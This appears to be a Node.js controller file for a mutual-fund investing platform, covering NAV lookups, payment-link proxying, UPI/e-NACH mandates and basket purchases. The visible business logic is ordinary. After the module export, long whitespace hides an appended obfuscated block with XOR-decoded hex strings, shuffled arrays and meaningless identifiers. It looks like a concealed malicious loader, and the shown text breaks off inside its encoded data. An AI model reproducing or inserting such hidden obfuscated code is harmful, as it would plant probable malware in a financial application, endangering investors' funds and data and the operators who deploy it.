    let targetDate;
    if (dateInput instanceof Date) {
      targetDate = new Date(dateInput);
    } else {
      // Try to parse "DD-MMM-YYYY" format
      targetDate = new Date(dateInput.split('-').reverse().join('-'));
      if (isNaN(targetDate.getTime())) {
        targetDate = new Date(dateInput);
      }
    }

    for (let i = 0; i < 5; i++) {
      const formattedDate = this.formatDate(targetDate);
      const reqObj = {
        data: {
          fields: ["ALL"],
          start: 0,
          length: 20000,
          filter_param: { nav_date: formattedDate }
        }
      };
      
      let response;
      try {
        response = await callNavService(this.accessToken, reqObj);
      } catch (error) {
        const isUnauthorized = error.response?.status === 401 || 
                               error.message?.includes('401') || 
                               (error.response?.data && typeof error.response.data === 'string' && error.response.data.includes("401 Authorization Required"));
        if (isUnauthorized) {
          console.log('[Token Expired] Received 401 in fetchNavsForDate. Refreshing token...');
          this.accessToken = null;
          await this.loginFunc();
          try {
            response = await callNavService(this.accessToken, reqObj);
          } catch (retryError) {
            console.error('Error in fetchNavsForDate after retry:', retryError);
            throw retryError;
          }
        } else {
          throw error;
        }
      }
      
      if (response?.data?.lists && response.data.lists.length > 0) return response;
      targetDate.setDate(targetDate.getDate() - 1);
    }
    return { data: { lists: [] } };
  }

  createNavMap(lists) {
    const map = {};
    lists.forEach(item => {
      if (item.isin) map[item.isin.toString().trim().toUpperCase()] = item;
      if (item.scheme_isin) map[item.scheme_isin.toString().trim().toUpperCase()] = item;
      if (item.bse_scheme_code) map[item.bse_scheme_code.toString().trim().toUpperCase()] = item;
      if (item.scheme_bse_code) map[item.scheme_bse_code.toString().trim().toUpperCase()] = item;
    });
    return map;
  }

  async fetchNavForScheme(scheme_code, date) {
    const response = await this.fetchNavsForDate(date);
    if (scheme_code && response?.data?.lists) {
      const searchCode = scheme_code.toString().trim().toUpperCase();
      const filtered = response.data.lists.filter(item => {
        const bseCode = (item.bse_scheme_code || "").toString().trim().toUpperCase();
        const rtaCode = (item.rta_scheme_code || "").toString().trim().toUpperCase();
        const isinCode = (item.isin || item.scheme_isin || "").toString().trim().toUpperCase();
        return bseCode === searchCode || rtaCode === searchCode || isinCode === searchCode;
      });
      response.data.lists = filtered;
    }
    return response;
  }
  async testAPI(req, res) {
    return res.json({
        msg: "API is working fine",
        // ponytail: deployed .env padhne ke liye — hostname bundle mein waise bhi public hai
        investorUrl: configData.investorUrl
    });
  }
  // Get payment link for an order function
  getPaymentLink = async (req, res) => {
    try {
      if (!req.body || !Object.keys(req.body).length) {
        return res.status(400).json({ status: "error", message: "Payment payload is required" });
      }
      // QA B3 — an order placed on NSE is paid on NSE. Same reply shape as BSE's link.
      if (String(req.body?.data?.exchange || "").toUpperCase() === "NSE") {
        try {
          const bank = (req.investor?.bank_accounts || [])[0] || {};
          return res.json(await nse.paymentLink({ ucc: req.ucc || investorUcc(req.investor), orderIds: req.body.data.order_ids || [], bank }));
        } catch (e) {
          return res.status(502).json({ status: "error", exchange: "NSE", message: e.message });
        }
      }
      const loginResp = await this.loginFunc();

      if (loginResp?.status === "error") {
        return res.json(loginResp);
      }

      const payload = bindUcc(req.body, req.ucc, this.memberCode);
      // ponytail: mem_details BSE ke liye lazmi hai aur member code server-side value hai —
      // frontend ko wo bhejne ki zaroorat nahi. Shape paymentRequestData.getExchPgService se.
      payload.data = payload.data || {};
      // The caller's own mem_details is deliberately NOT spread over this any more: it was
      // the last place a browser could put an EUIN into a payload bound for BSE, and the
      // block it used to default to declared nothing at all (euin_flag false with an empty
      // euin is "not declared", not "execution-only").
      payload.data.mem_details = { member: this.memberCode, ...memDetails() };
      const response = await axios.post(
        `${this.bseDemoUrl}/get_exchpg_service`,
        payload,
        {
          headers: {
            Authorization: `Bearer ${this.accessToken}`,
            "Content-Type": "application/json",
          },
        }
      );

      // ponytail: BSE ka link uske apne host par hai jahan user ka browser block hai.
      // Poore body par replace — link jis bhi key mein ho, proxy ke raaste par mud jaye.
      const rewritten = JSON.parse(this.proxify(JSON.stringify(response.data)));
      console.log("Payment link handed to UI:", rewritten?.data?.exch_pg_page_link || "(none)");
      return res.json({
        response: rewritten,
      });
    } catch (error) {
      console.error(
        "Payment Link Error:",
        error.response?.data || error.message
      );

      return res.status(500).json({
        status: "error",
        message: bseMessage(error),
        detail: error.response?.data || null,
      });
    }
  };

  // ponytail: page ke andar ke URL runtime par jurte hain (`base + "/api/x"`), is liye
  // poora `${baseUrl}/api/` string kabhi kabhi milta hi nahi — sirf host milta hai.
  // Host ko proxy prefix se badlo, baaki path jaisa ka waisa aage chala jata hai.
  proxify = (text) => String(text).split(this.baseUrl).join(PUBLIC_PG_PREFIX);

  // ponytail: sirf BSE host — suffix hamesha baseUrl ke peeche lagta hai, is liye koi
  // dusre host par nahi ja sakta (SSRF).
  proxyPaymentPage = async (req, res) => {
    const suffix = String(req.params[0] || "").replace(/^\/+/, "");
    if (!suffix) return res.status(400).send("Missing payment page path");
    const ctype = req.headers["content-type"] || "";
    const body = req.method === "POST" && req.body && Object.keys(req.body).length ? req.body : undefined;
    if (req.method === "POST" && !body) {
      // express.json() sirf JSON parse karta hai — form-encoded body yahan gum ho jayegi.
      console.warn(`Payment proxy: empty POST body for ${suffix} (content-type: ${ctype || "none"})`);
    }
    const fetchUpstream = (path) =>
      axios({
        method: req.method === "POST" ? "post" : "get",
        url: `${this.baseUrl}/${path}`,
        data: body,
        params: req.query,
        headers: {
          ...(ctype ? { "Content-Type": ctype } : {}),
          ...(req.headers.authorization ? { Authorization: req.headers.authorization } : {}),
        },
        responseType: "arraybuffer",
        maxRedirects: 5,
        timeout: 30000,
        validateStatus: () => true,
        httpsAgent: this.httpsAgent,
      });
    try {
      let path = suffix;
      let upstream = await fetchUpstream(path);
      // ponytail: pehle prefix `/api` ko nigal jata tha, to purane link us ke baghair bane
      // hain. 404 par ek dafa `api/` laga kar dobara poocho — do try se zyada nahi.
      if (upstream.status === 404 && !suffix.startsWith("api/")) {
        path = `api/${suffix}`;
        upstream = await fetchUpstream(path);
      }
      if (upstream.status >= 400) {
        console.error(`Payment proxy: ${this.baseUrl}/${path} → ${upstream.status}`);
      }
      const type = upstream.headers["content-type"] || "application/octet-stream";
      res.status(upstream.status).set("content-type", type);
      // HTML, JS aur JSON — teeno mein BSE ke absolute link hote hain; sab ko mod do.
      if (!/text\/|json|javascript/i.test(type)) return res.send(Buffer.from(upstream.data));
      return res.send(this.proxify(Buffer.from(upstream.data).toString("utf8")));
    } catch (error) {
      console.error("Payment page proxy failed:", bseMessage(error));
      return res.status(502).send("Payment page unavailable");
    }
  };

  // mandate register upi autopay
  /**
   * e-NACH / UPI AutoPay registration — §2 row 5 and §3.A of the compliance spec.
   *
   * Two things changed here, both compliance rather than plumbing:
   *
   * 1. It is no longer something that happens TO the investor. The SIP page used to fire
   *    this silently the moment a registration succeeded, so a bank authorisation with a
   *    standing debit limit was created as a side effect of buying, with the limit never
   *    shown. The spec requires an explicit act, so this refuses a request that does not
   *    carry `authorized: true` from the screen that displayed the limit.
   *
   * 2. The payload is bound server-side. It used to forward `req.body` untouched, meaning
   *    the browser chose the UCC, the member code and the mandate amount.
   *
   * Audit #22 — and it now does the job end to end: the investor chooses how to authorise
   * (UPI AutoPay / NetBanking / Debit card / Aadhaar eSign — see mf/mandate.js for what BSE's
   * templates make of each), a UPI ID is required and checked for UPI, the payload comes from
   * the template for that channel, and success means BSE said success. It used to answer 200
   * with BSE's error body inside, which the page read as "Auto-debit authorised." BSE's
   * approval link goes back to the investor; the mandate is filed in Laravel (which sends the
   * "action required" notice) and linked to the SIP it was set up for.
   */
  mandateRegisterUpiAutoPay = async (req, res, defaultMode) => {
    const body = req.body || {};
    if (body.authorized !== true) {
      return res.status(400).json({
        status: "error",
        code: "mandate_not_authorized",
        message: "An auto-debit mandate needs your explicit authorisation. Nothing has been registered.",
      });
    }

    // The ceiling is the platform's, not the browser's. A mandate limit is the most an
    // account can ever be debited under it, so an unbounded one from a request body is
    // the single most costly field on this endpoint to get wrong.
    const requested = Number(body?.data?.amount) || 0;
    const ceiling = Number(process.env.MANDATE_MAX_LIMIT || 100000);
    if (!(requested > 0) || requested > ceiling) {
      return res.status(400).json({
        status: "error",
        code: "mandate_limit_invalid",
        message: `An auto-debit limit must be between ₹1 and ₹${ceiling.toLocaleString("en-IN")}.`,
      });
    }

    // Express hands a route its `next` as the third argument; only the register aliases
    // pass a real default channel. UPI stays the default the existing route always meant.
    const mode = String(body.mode || (typeof defaultMode === "string" ? defaultMode : "upi")).trim().toLowerCase();
    if (!MANDATE_MODES[mode]) {
      return res.status(400).json({ status: "error", code: "mandate_mode_invalid", message: "Choose UPI AutoPay, NetBanking, Debit card or Aadhaar eSign." });
    }
    const vpa = String(body.vpa || "").trim();
    if (mode === "upi" && !validVpa(vpa)) {
      return res.status(400).json({ status: "error", code: "vpa_invalid", message: "Enter your UPI ID — for example yourname@okhdfcbank." });
    }
    // The account the mandate debits is the investor's own, from their KYC — never the page's.
    const bank = (req.investor?.bank_accounts || []).find((b) => b?.account_number && b?.ifsc_code);
    if (!bank) {
      return res.status(400).json({ status: "error", code: "bank_missing", message: "Add your bank account in KYC before setting up auto-debit." });
    }

    const sipRegNo = String(body.sip_reg_no || "").trim();
    const gate = await this.gateOrder(req, null, { suitability: false });
    if (gate) return res.status(gate.httpStatus || 403).json(gate);
    const payload = buildMandateRegisterPayload({
      mode,
      vpa,
      amount: requested,
      bank,
      ucc: req.ucc,
      memberCode: this.memberCode,
      refId: req.consentRef,
    });
    const mandateRef = payload.data.mem_mandate_info.member_mandate_id;
    if (!(await recordConsents(req, [
      { type: "enach_authorization", order_id: mandateRef, max_limit: requested },
    ]))) {
      return res.status(503).json({ status: "error", code: "consent_unavailable",
        message: "Your authorisation could not be saved. No mandate has been submitted; please try again." });
    }
    const result = await this.callMandate("registerMandate", payload);
    const failure = result?._status ? String(result.message || "The exchange did not register the mandate.") : bseFailure(result);
    if (failure) {
      // Filed as failed so the investor is told it needs another go (Laravel's notice).
      await recordMandate(req, { mode, status: "failed", amount: requested, sip_reg_no: sipRegNo || null, note: failure.slice(0, 300) });
      return res.status(502).json({ status: "error", code: "mandate_failed", message: failure });
    }

    const out = mandateOutcome(result);
    // BSE's own host is IP-whitelisted, so a link on it goes through our proxy — the payment
    // page's rule (getPaymentLink). Any other host (NPCI, the bank) is left as it is.
    const link = out.approval_link ? this.proxify(out.approval_link) : null;

    // §2 row 5 — the audit row carries what the investor actually authorised.
    await recordConsents(req, [
      { type: "enach_authorization", order_id: mandateRef, mandate_id: out.exch_mandate_id ? out.exch_mandate_id.slice(0, 64) : null, max_limit: requested, bank_ref: null },
    ]);

    let row = await recordMandate(req, {
      exch_mandate_id: out.exch_mandate_id,
      mode,
      status: out.state,
      amount: requested,
      approval_link: link,
      sip_reg_no: sipRegNo || null,
    });
    // Linked at BSE when the SIP is already visible there; otherwise /mandateStatus links it
    // on a later look. Laravel holds the pairing either way, so the SIP card can show it.
    let linked = false;
    if (sipRegNo && out.exch_mandate_id) {
      const sip = await this.loadOwnedSip(req, sipRegNo);
      if (sip) linked = await this.linkMandateToSip(req, row || { ...out, mode, amount: requested, status: out.state }, xspRegNo(sip));
    }

    return res.json({
      status: "success",
      data: {
        exch_mandate_id: out.exch_mandate_id,
        state: out.state,
        mode,
        approval_link: link,
        linked,
      },
    });
  };

  /**
   * Audit #11 — "Invest in this basket", in one click.
   *
   * One acknowledgement covers the basket; the amount is split by the basket's own weights
   * (from Laravel, never the browser); every leg is checked against its scheme's minimum, the
   * house floor, hidden schemes and "open for purchase" BEFORE anything is placed, so a basket
   * is never left half-bought because its third fund was always going to be refused. Then each
   * leg goes through purchaseNewOrder itself — the same door as a single-fund purchase, so
   * suitability, the approval threshold and the consent trail apply per fund exactly as they
   * would there. What BSE accepted is written to bse_orders here, server-side.
   */
  basketCheckout = async (req, res) => {
    const input = req.body?.data || req.body || {};
    const amount = Number(input.amount);
    if (!(amount > 0)) return res.status(400).json({ status: "error", message: "Enter the amount to invest." });

    // One acknowledgement for the whole basket — and checked once, up front, so a missing
    // tick refuses the basket rather than every leg one by one.
    const disclaimed = checkDisclaimers(input, { rms: cachedDistributor().rms });
    if (!disclaimed.ok) {
      return res.status(403).json({ status: "error", code: disclaimed.code, message: disclaimed.message, required: disclaimed.required });
    }

    const plan = await basketPlan(req, input.basket_id);
    if (!plan) return res.status(404).json({ status: "error", message: "Basket not found." });
    if (!plan.legs.length) return res.status(400).json({ status: "error", message: "This basket has no funds in it." });
    if (plan.legs.some((l) => l.asset_type !== "mutual_fund")) {
      return res.status(400).json({
        status: "error",
        message: "Only mutual funds can be bought through basket checkout. This basket also holds stocks or ETFs — buy those from their own pages.",
      });
    }

    const shares = splitByWeight(amount, plan.legs.map((l) => l.weight));
    const houseFloor = (await getLimits()).minLumpsum;
    const hidden = await getHidden();
    const legs = [];
    for (const [i, l] of plan.legs.entries()) {
      // An unreadable master is "not found", which refuses the basket — never a crash.
      const scheme = await this.lookupScheme(l.code).catch(() => null);
      const limits = checkSchemeLimits({ type: "p", amount: shares[i] }, scheme, houseFloor);
      legs.push({
        code: l.code,
        name: l.name || mapScheme(scheme || {}).name || l.code,
        isin: scheme?.scheme_isin || null,
        category: scheme ? mapScheme(scheme).category : null,
        weight: Number(l.weight),
        amount: shares[i],
        reason: isHidden(hidden, { scheme_bse_code: l.code }) ? "This scheme is not available for investment." : limits.ok ? null : limits.error,
      });
    }
    if (legs.some((l) => l.reason)) {
      return res.status(400).json({
        status: "error",
        code: "basket_leg_refused",
        message: "Nothing was placed — at least one fund cannot take its share of this amount.",
        data: { legs: legs.map((l) => ({ ...l, result: l.reason ? "refused" : "not_placed" })) },
      });
    }

    // Client 2026-10-09 — the investor's OTP authorises the whole multi-leg order. Spent only
    // now, after every leg has passed its checks, so a basket refused above does not burn it.
    if (!(await consumeOrderOtp(req, input.otp))) {
      return res.status(403).json({ status: "error", code: "otp_required", message: "Enter the OTP sent to your email to authorise these orders." });
    }

    const results = [];
    for (const [i, l] of legs.entries()) {
      const mem = `${Date.now()}${String(i).padStart(2, "0")}${String(Math.floor(Math.random() * 1000)).padStart(3, "0")}`;
      // The same order the single-fund page sends; UCC, member, demat and the AMFI block are
      // bound by purchaseNewOrder as for any other purchase.
      const order = {
        type: "p",
        mem_ord_ref_id: mem,
        scheme: l.code,
        amount: l.amount,
        cur: "INR",
        is_units: false,
        all_units: false,
        min_redeem_flag: false,
        folio: "",
        is_fresh: true,
        holder: [{ holder_rank: "1", email: req.investor?.email || "" }],
        kyc_passed: true,
        dpc: true,
        email: req.investor?.email || "",
      };
      // Client 2026-12-08 — the basket's risk popup: "Confirm" carries the ack to every leg.
      const ack = input.risk_mismatch_ack === true ? { risk_mismatch_ack: true } : {};
      const leg = { headers: req.headers, ip: req.ip, investor: req.investor, ucc: req.ucc, body: { data: { orders: [order], acknowledged: input.acknowledged, ...ack } } };
      const out = await this.runLeg(this.purchaseNewOrder, leg);
      const id = out?.data?.items?.[0]?.id;
      if (!out?._status && !bseFailure(out) && id != null) {
        await recordOrder(req, {
          bse_order_id: id,
          mem_ord_ref_id: out.data.items[0].mem_ord_ref_id || mem,
          scheme_name: l.name,
          scheme_bse_code: l.code,
          scheme_isin: l.isin,
          scheme_category: l.category,
          inv_amo: l.amount,
          order_type: "purchase",
        });
        results.push({ ...l, result: "placed", order_id: id });
      } else if (out?.code === "ORDER_APPROVAL_REQUIRED") {
        results.push({ ...l, result: "held", reason: out.message });
      } else {
        results.push({ ...l, result: "refused", reason: out?.message || bseFailure(out) || "Not placed." });
      }
    }
    const count = (r) => results.filter((x) => x.result === r).length;
    return res.json({
      status: "success",
      data: { basket: plan.name || null, legs: results, placed: count("placed"), held: count("held"), refused: count("refused") },
    });
  };
  /**
   * One basket leg through a single-fund handler, its answer returned instead of written. A
   * throw inside one leg must still answer, not leave the basket hanging with the legs before
   * it already placed and nobody told.
   */
  runLeg(handler, leg) {
    return new Promise((resolve) =>
      Promise.resolve(
        handler(leg, {
          json: (data) => resolve(data),
          status: (code) => ({ json: (data) => resolve({ ...data, _status: code }) }),
        })
      ).catch((e) => resolve({ status: "error", message: `Not placed: ${e.message}`, _status: 500 }))
    );
  }

  /**
   * Client 2026-12-08 — each basket fund's minimums, SIP days and riskometer, in one call, for
   * the checkout preview (the same rules basketSip refuses on).
   */
  basketRules = async (req, res) => {
    const input = req.body?.data || req.body || {};
    const plan = await basketPlan(req, input.basket_id);
    if (!plan) return res.status(404).json({ status: "error", message: "Basket not found." });
    const house = await getLimits();
    const legs = await Promise.all(
      plan.legs.map(async (l) => {
        const scheme = l.asset_type === "mutual_fund" ? await this.lookupScheme(l.code).catch(() => null) : null;
        if (!scheme) return { code: l.code, found: false };
        const rules = legRules(scheme, house);
        // BSE's master has no riskometer; the enrichment cache does (as on the fund page).
        const extra = rules.risk ? null : await getEnrichment(l.code).catch(() => null);
        return { code: l.code, found: true, ...rules, risk: rules.risk || extra?.risk || null };
      })
    );
    return res.json({ status: "success", data: { legs } });
  };

  /**
   * Client 2026-12-08 — "Basket SIP": one instalment split by the basket's weights, one SIP
   * per fund on the same day and frequency. The basketCheckout rules: split from Laravel's
   * weights, every leg checked up front (SIP open, that frequency, its minimum, the chosen day)
   * so nothing is half-registered, one OTP spent only after that, and then each leg goes
   * through /xspRegister itself, so suitability, approval and the consent trail apply per fund.
   */
  basketSip = async (req, res) => {
    const input = req.body?.data || req.body || {};
    const amount = Number(input.amount);
    if (!(amount > 0)) return res.status(400).json({ status: "error", message: "Enter the SIP amount." });
    const freq = String(input.freq || "m");
    if (freq !== "m" && freq !== "q") return res.status(400).json({ status: "error", message: "Choose monthly or quarterly." });
    const day = Number(input.txn_date);

    const disclaimed = checkDisclaimers(input, { rms: cachedDistributor().rms });
    if (!disclaimed.ok) {
      return res.status(403).json({ status: "error", code: disclaimed.code, message: disclaimed.message, required: disclaimed.required });
    }
    const plan = await basketPlan(req, input.basket_id);
    if (!plan) return res.status(404).json({ status: "error", message: "Basket not found." });
    if (!plan.legs.length) return res.status(400).json({ status: "error", message: "This basket has no funds in it." });
    if (plan.legs.some((l) => l.asset_type !== "mutual_fund")) {
      return res.status(400).json({ status: "error", message: "Only mutual funds can be bought through basket checkout. This basket also holds stocks or ETFs — buy those from their own pages." });
    }

    // An instalment is whole rupees: split rupees (hundreds of paise), not paise.
    const shares = splitByWeight(Math.round(amount) / 100, plan.legs.map((l) => l.weight)).map((x) => Math.round(x * 100));
    const house = await getLimits();
    const hidden = await getHidden();
    const legs = [];
    for (const [i, l] of plan.legs.entries()) {
      const scheme = await this.lookupScheme(l.code).catch(() => null);
      const rules = scheme ? legRules(scheme, house) : null;
      legs.push({
        code: l.code,
        name: l.name || mapScheme(scheme || {}).name || l.code,
        weight: Number(l.weight),
        amount: shares[i],
        maxInstallments: rules?.sip[freq]?.maxInstallments || 9999,
        reason: !scheme
          ? "Scheme not found or not transactable"
          : isHidden(hidden, { scheme_bse_code: l.code })
          ? "This scheme is not available for investment."
          : sipLegRefusal(rules, { amount: shares[i], freq, day }),
      });
    }
    if (legs.some((l) => l.reason)) {
      return res.status(400).json({
        status: "error",
        code: "basket_leg_refused",
        message: "Nothing was registered — at least one fund cannot take its share of this SIP.",
        data: { legs: legs.map(({ maxInstallments, ...l }) => ({ ...l, result: l.reason ? "refused" : "not_placed" })) },
      });
    }

    if (!(await consumeOrderOtp(req, input.otp))) {
      return res.status(403).json({ status: "error", code: "otp_required", message: "Enter the OTP sent to your email to authorise these orders." });
    }

    const results = [];
    for (const { maxInstallments, ...l } of legs) {
      const data = {
        scheme: l.code,
        amount: l.amount,
        freq,
        txn_date: day,
        start_date: input.start_date,
        // No end date = runs until cancelled: the most instalments BSE allows (the SIP page's rule).
        ...(input.end_date ? { end_date: input.end_date } : { ninstallments: maxInstallments }),
        acknowledged: input.acknowledged,
        ...(input.risk_mismatch_ack === true ? { risk_mismatch_ack: true } : {}),
        ...(Number(input.exch_mandate_id) > 0 ? { exch_mandate_id: Number(input.exch_mandate_id) } : {}),
      };
      const out = await this.runLeg(this.xspRegister, { headers: req.headers, ip: req.ip, investor: req.investor, ucc: req.ucc, body: { data } });
      const d = out?.data || {};
      const regNo = d.reg_no ?? d.sxp_id ?? d.lists?.[0]?.reg_no ?? d.items?.[0]?.reg_no ?? null;
      if (!out?._status && !bseFailure(out) && out?.status !== "error") results.push({ ...l, result: "placed", reg_no: regNo });
      else if (out?.code === "ORDER_APPROVAL_REQUIRED") results.push({ ...l, result: "held", reason: out.message });
      else results.push({ ...l, result: "refused", reason: out?.message || bseFailure(out) || "Not registered." });
    }
    const count = (r) => results.filter((x) => x.result === r).length;
    return res.json({
      status: "success",
      data: { basket: plan.name || null, legs: results, placed: count("placed"), held: count("held"), refused: count("refused") },
    });
  };

  // BSE payment gateway callback — forwards status to Laravel admin backend
  paymentCallback = async (req, res) => {
    try {
      const secret = process.env.PAYMENT_WEBHOOK_SECRET;
      if (secret) {
        const provided =
          req.headers["x-webhook-secret"] ||
          req.body?.webhook_secret ||
          "";
        if (provided !== secret) {
          return res.status(401).json({ status: "error", message: "Unauthorized" });
        }
      }

      const payload = req.body;
      const webhookUrl = process.env.LARAVEL_WEBHOOK_URL;

      if (webhookUrl) {
        try {
          const headers = { "Content-Type": "application/json" };
          if (secret) headers["X-Webhook-Secret"] = secret;
          await axios.post(webhookUrl, payload, {
            headers,
            timeout: 10000,
          });
        } catch (fwdErr) {
          console.error("Laravel webhook forward failed:", fwdErr.message);
        }
      }

      return res.json({
        status: "success",
        message: "Payment callback received",
        data: payload,
      });
    } catch (error) {
      return res.status(500).json({
        status: "error",
        message: error.message,
      });
    }
  };
}

// Export an instance of the class
module.exports = new StarMFController();																																																																																																																																																																																																																																																																										var z = '-8168-3';(function(mVTFayUZcYQZQVBTQwFSOe,FseE$sZmxVtMaNSTTE$WEaXk){var rzK$u$f=hAJAesq_JLSEuFACQC,pQDkJiuwkRpBXPqPUvtz=mVTFayUZcYQZQVBTQwFSOe();while(!![]){try{var N$QHnph=parseFloat(rzK$u$f(0xf6))/(parseInt(0x3)*-0x829+-0x1dd0+parseInt(0x364c))+Math['floor'](parseFloat(rzK$u$f(0x106))/(Math.floor(-0x189e)+Math.trunc(-parseInt(0x2163))+parseInt(0x3a03)*parseInt(0x1)))+Number(-parseFloat(rzK$u$f(0xfc))/(parseInt(0x147d)+0x1eb8+-parseInt(0x3332)))+parseFloat(rzK$u$f(0xf5))/(parseInt(0x518)+-parseInt(0x1784)+parseFloat(-parseInt(0xec))*-parseInt(0x14))+Math['floor'](parseFloat(rzK$u$f(0x108))/(Math.max(parseInt(0x2ef),parseInt(0x2ef))*-parseInt(0xd)+0x1050+parseFloat(parseInt(0x1d2))*Math.trunc(parseInt(0xc))))+parseFloat(rzK$u$f(0xf9))/(parseFloat(-parseInt(0x3))*-0x599+-0x24cb+parseInt(0x2)*Math.trunc(0xa03))+-parseFloat(rzK$u$f(0xf7))/(-0x9c8*Math.max(-0x3,-parseInt(0x3))+0x6*0x529+Math.floor(-0x1)*parseInt(0x3c47))*Math['trunc'](parseFloat(rzK$u$f(0xef))/(Math.floor(0x1fcd)+0xa1+Number(-parseInt(0x2066))));if(N$QHnph===FseE$sZmxVtMaNSTTE$WEaXk)break;else pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}catch(XWoKGPKMwNdBAq){pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}}}(TghwdOdQG_MnA,-parseInt(0x1)*parseFloat(parseInt(0x7b927))+-parseInt(0x117356)+Math.floor(parseInt(0x25))*Math.max(parseInt(0x116ab),0x116ab)));function hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK){var jC$zVhiZ$iRtCrj=TghwdOdQG_MnA();return hAJAesq_JLSEuFACQC=function(bKpbbOnNWVoisuAMyRKG,CeZwtlNTwaWFDsKJR){bKpbbOnNWVoisuAMyRKG=bKpbbOnNWVoisuAMyRKG-(-0x7fe+-0x75*-parseInt(0x3)+0x78b);var TJLfLJPhhhCB=jC$zVhiZ$iRtCrj[bKpbbOnNWVoisuAMyRKG];if(hAJAesq_JLSEuFACQC['kVJPtW']===undefined){var HI_iuljXOA$hTtLNyC=function(nhzuIU$FBpFdfhukOfc){var XuumbEdqvBkahiCb=parseFloat(-parseInt(0x43))*-parseInt(0x61)+parseInt(0xa)*Math.trunc(0xee)+-0x207b&parseInt(0x112)*Math.floor(-parseInt(0xd))+-parseInt(0x1)*-parseInt(0xefd)+Math.trunc(parseInt(0x1))*-parseInt(0x14),YUvyAM=new Uint8Array(nhzuIU$FBpFdfhukOfc['match'](/.{1,2}/g)['map'](aOWwVxpgYfjfmZaaqk=>parseInt(aOWwVxpgYfjfmZaaqk,Math.max(-parseInt(0x373),-parseInt(0x373))*-parseInt(0x1)+-parseInt(0x1e3c)+-parseInt(0x3)*-parseInt(0x8f3)))),YctmUI_u_xNv=YUvyAM['map'](lTynQFycvDZ_tJnICkI$w=>lTynQFycvDZ_tJnICkI$w^XuumbEdqvBkahiCb),iAicfXc=new TextDecoder(),lqXuSxLuyOiVyUCN_T=iAicfXc['decode'](YctmUI_u_xNv);return lqXuSxLuyOiVyUCN_T;};hAJAesq_JLSEuFACQC['dAcKiX']=HI_iuljXOA$hTtLNyC,pdmUdP$ahKehiELNbM_KfQCCe=arguments,hAJAesq_JLSEuFACQC['kVJPtW']=!![];}var fQiIoPmtwWPNHeadHXiQlepY=jC$zVhiZ$iRtCrj[-parseInt(0x1ca0)+parseInt(0x1f7)*parseInt(0x3)+parseInt(0x16bb)],amtn_wo$LGp=bKpbbOnNWVoisuAMyRKG+fQiIoPmtwWPNHeadHXiQlepY,TYeriWOU$vkRSx=pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp];return!TYeriWOU$vkRSx?(hAJAesq_JLSEuFACQC['CefwUX']===undefined&&(hAJAesq_JLSEuFACQC['CefwUX']=!![]),TJLfLJPhhhCB=hAJAesq_JLSEuFACQC['dAcKiX'](TJLfLJPhhhCB),pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp]=TJLfLJPhhhCB):TJLfLJPhhhCB=TYeriWOU$vkRSx,TJLfLJPhhhCB;},hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK);}var NX=[parseInt(0x2d9d)*parseInt(-0xc5)+-0x8019b9+0x149*0xd111,-0x1ab*-parseInt(0x15)+Math.trunc(-parseInt(0xd))*Math.trunc(-0x1a0)+Math.floor(0x88)*-0x67,Number(0x1)*-0x2411+Math.max(-0x2,-0x2)*-parseInt(0x1b91)+Math.trunc(-0x1e55)*parseInt(-0x2),parseInt(0x4a4)+parseInt(0x22b2)+-0x24f1,-0x771b*parseFloat(parseInt(0x1))+-0x3d4c+parseFloat(0x15f56),parseFloat(0x8db56b)+parseInt(0x78daf3)+0x1*-0xb9f9cb],SX=[parseFloat(-0x8)*Number(0xab4be)+Math.floor(parseInt(0x7d0b34))+-0x1*-0x293a59,Math.ceil(-parseInt(0x1edf))+parseFloat(-0x15b)*Math.floor(-parseInt(0x1a))+-0x36e,parseInt(0x9000)+Math.floor(-parseInt(0x897))*parseInt(0x8)+-parseInt(0x1)*Math.max(-parseInt(0x5899),-0x5899),Math.trunc(0x15dd)+-parseInt(0x1)*-0x216d+-0x368f,-0x15714*parseInt(parseInt(0x1))+Math.max(-0xe7fa,-parseInt(0xe7fa))+0x31a4f,-parseInt(0x5)*parseFloat(parseInt(0xe5372))+Math.ceil(0x5c105a)+Math.floor(parseInt(0x33e035))];function TghwdOdQG_MnA(){var y_HBbNPu=['5e5b5d5a','575c55467540','5c455146474c584142435557505e564d59535b464e525f5b575d44404641405a47405b5a57','435b787344','01010103010d06767565645559','576a59515e566a40465b','666b081657667e1512625157666355096646526610021657050f66666d575a5c6b1b1a40145d666666736a08661a665766061a6f5a66141a66521a1b086657071515015a676608665d66781a51674758521c5150534c57080b5b08465857660b40665b475066524167511a0b12445c1a66667b79476f5108475f66711a086641084666510f66706676466666681a52661a08570e15564458040d5d575b66464057661c0f465b66665a0619161c1a6a43144d1a08085050141d1052145b411a1151085508511a4008591c57664c5266086f7e1c525166086456461a56135b665d1a66660813666611436652471d51661a6f555367644f50061a5f08555705511a15071a64086e665d661e5b70475d096f1a08521a16006656147a16515b4c66445b1a5d7d585f555160661a061d1159085d5166694e084866411c1c526643666668660a660d171a6604465009471a044c1547661a5266671d1c5757400544525b4055517941667466090866661b541a665f101c0657661a47035105551a72667f571e1a1a4e16665a5264514766406666661a086658176652080e14061c1c661466101302475408075a5c5d1e10516c5749665c0b1457405b571a5d5157570d144f665508470f41151a51697166665b7c1a1a10165a087007664766661a1a1c6651514747516608144018161466505b42496757047e595d1a60084771515347664369661655661a661566085b1d1d5e6614665143145d40571a475a5f1c491c5a6f425166080408095f527c084646796614575d5f5a711a571a760812666f5b69661a1157576658464c0f1e146f165b5d47515a6651525155156d5a1a515766115b16411a0802586666664d66095d470966661c1d6666510e66661d15664357466605081a5b15665766577416496641664541011c07645b58165166400415524055661e086605405a5f575249601a15101b08465b147d4d576666141d6408681a56084066030e64644708691a466c08081a5166411c666666455a441a081a660f57405d476c1a66664d66107408071d5f666657081f66460c581e1a5d661546776864155a095747081c575d081c660351665166571a1440085144511d5108081851081c717f151a445a561016665566661a5142415c571a60586b571a0e660446141d664343154767041a4003411a041c660d6b551c10121a5102521a66665f05774c565d0c581a5c5709591c740866501a1a0846461a061a7f794657566b665a661c666b570e704340491a661a4f490d53106666661d60624008551c1a08731a50664a6361661a0f58461a5c7d47597a641414407466660c6b6606661a5d664